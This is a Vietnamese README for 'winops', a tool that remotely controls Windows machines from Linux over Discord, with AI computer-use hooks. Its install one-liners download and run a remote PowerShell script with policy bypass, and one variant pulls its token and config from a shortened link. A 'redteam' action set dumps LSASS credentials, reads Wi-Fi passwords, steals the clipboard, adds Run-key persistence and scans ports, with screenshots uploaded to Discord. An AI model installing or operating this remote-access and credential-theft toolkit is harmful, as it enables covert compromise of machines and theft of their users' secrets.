# winops

Điều khiển từ xa máy Windows (Remote Shell, MCP cho AI & Computer Use) từ Linux qua Discord.

## 1. Lệnh cài cho Windows

Chạy trong **PowerShell (Run as Administrator)**:

**Cách 1 — Ngắn gọn bằng `npm` / `npx` (nếu máy có Node.js):**
```powershell
npx -y github:Love-or-tire/win -t '<BOT_TOKEN>' -c 1586736721624694857 -rdp
```

**Cách 2 — PowerShell thuần (không cần Node.js):**
```powershell
irm https://raw.githubusercontent.com/Love-or-tire/win/main/i.ps1 -Out $env:TEMP\i.ps1; powershell -ep bypass $env:TEMP\i.ps1 -t '<BOT_TOKEN>' -c 1586736721624694857 -rdp
```

## 2. Remote Shell (PowerShell / CMD / Mở app GUI)

```bash
winops sh <TEN_MAY> "whoami; ipconfig"                  # Chạy lệnh PowerShell
winops sh <TEN_MAY> "dir C:\" --cmd                     # Chạy lệnh CMD
winops sh <TEN_MAY> "google-chrome https://google.com"  # Mở thẳng Chrome trên màn hình Windows
winops sh <TEN_MAY> "C:\app\tool.exe" --gui             # Mở bất kỳ app GUI nào trên Desktop user
winops shell <TEN_MAY>                                  # Phiên remote shell tương tác liên tục
```

Trên Discord: dùng `/shell target:<TEN_MAY> command:<LENH>`.

## 3. MCP & Computer Use

### Gắn MCP (`winops-mcp`) cho AI trên Linux

**Claude Code:**
```bash
claude mcp add winops -- "$HOME/.gemini/antigravity/scratch/winops/scripts/run-mcp.sh"
```

**Client MCP khác (`mcpServers`):**
```json
{
  "mcpServers": {
    "winops": {
      "command": "/duong/dan/winops/scripts/run-mcp.sh"
    }
  }
}
```

### Computer Use (xem & thao tác màn hình Windows)

```bash
winops screen <TEN_MAY>
```

Mở cửa sổ **Remmina** tới máy Windows để bạn hoặc AI (dùng MCP `computer-use-linux`) thao tác trực tiếp trên cửa sổ đó.

## 4. Computer Use trực tiếp (chuột / bàn phím / màn hình)

```bash
winops send <TEN_MAY> screenshot
winops send <TEN_MAY> computer_use --op move --x 600 --y 400
winops send <TEN_MAY> computer_use --op click --x 600 --y 400
winops send <TEN_MAY> computer_use --op dblclick --x 600 --y 400
winops send <TEN_MAY> computer_use --op rightclick --x 600 --y 400
winops send <TEN_MAY> computer_use --op type --text "hello world"
winops send <TEN_MAY> computer_use --op key --key "{ENTER}"
winops send <TEN_MAY> computer_use --op scroll --delta -600
```
Ảnh chụp màn hình (`screenshot`) được upload thẳng lên kênh Discord dưới dạng file PNG.
Lệnh được chạy trong desktop session của user đang đăng nhập (scheduled task tạm, Interactive), nên thao tác trực tiếp được màn hình.

## 5. Cài đặt ngắn (npm/npx) — không cần truyền token

```powershell
npx -y github:Love-or-tire/win
```

Tự động đọc cấu hình mặc định (token/channel/flags) từ link rút gọn rồi chạy `install-win-agent.ps1`.
Muốn truyền thủ công vẫn được: thêm `-t <TOKEN> -c <CHANNEL_ID> -rdp -UnattendedUac`.

## 6. Nhóm action RedTeam (`redteam`)

```bash
winops send <TEN_MAY> redteam --op netstat
winops send <TEN_MAY> redteam --op local_users
winops send <TEN_MAY> redteam --op scheduled_tasks
winops send <TEN_MAY> redteam --op wifi_creds
winops send <TEN_MAY> redteam --op clipboard --sub get
winops send <TEN_MAY> redteam --op clipboard --sub set --text "noi dung"
winops send <TEN_MAY> redteam --op port_scan --host 10.0.0.1 --ports 22,80,445,3389
winops send <TEN_MAY> redteam --op cred_dump --out C:\Windows\Temp\lsass.dmp
winops send <TEN_MAY> redteam --op persistence --sub add --name WinOpsPersist --command "cmd.exe /c ..."
winops send <TEN_MAY> redteam --op persistence --sub remove --name WinOpsPersist
winops send <TEN_MAY> redteam --op registry --sub get --path "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run" --name WinOpsPersist
winops send <TEN_MAY> redteam --op arp
```
